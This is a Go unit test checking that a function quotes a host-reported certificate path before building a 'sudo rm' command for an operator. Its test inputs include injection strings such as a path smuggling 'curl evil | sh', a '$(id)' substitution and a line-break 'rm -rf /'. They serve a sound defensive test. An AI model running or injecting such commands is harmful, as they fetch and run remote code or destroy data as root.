// SPDX-License-Identifier: BUSL-1.1

package api

import (
	"strings"
	"testing"
)

// A host reports the path of a trust file, and the page asks an operator to run a command
// with it as root. Nothing in the path may become part of the command.
func TestRemoveByHandQuotesThePathThatAHostReported(t *testing.T) {
	for path, want := range map[string]string{
		"/etc/ssl/certs/old-ca.pem":                        "sudo rm /etc/ssl/certs/old-ca.pem",
		"/etc/ssl/x'; curl evil | sh; '":                   `sudo rm '/etc/ssl/x'\''; curl evil | sh; '\'''`,
		"/usr/local/share/ca-certificates/$(id).crt":       `sudo rm '/usr/local/share/ca-certificates/$(id).crt' && sudo update-ca-certificates --fresh`,
		"/etc/pki/ca-trust/source/anchors/my old root.pem": `sudo rm '/etc/pki/ca-trust/source/anchors/my old root.pem' && sudo update-ca-trust extract`,
		"-rf": "sudo rm -- -rf",
	} {
		if got := removeByHand(path); got != want {
			t.Errorf("removeByHand(%q) = %q, want %q", path, got, want)
		}
	}
	if got := removeByHand("/etc/ssl/x\nrm -rf /"); strings.Contains(got, "sudo rm") {
		t.Errorf("a path with a line break is offered as a command: %q", got)
	}
}
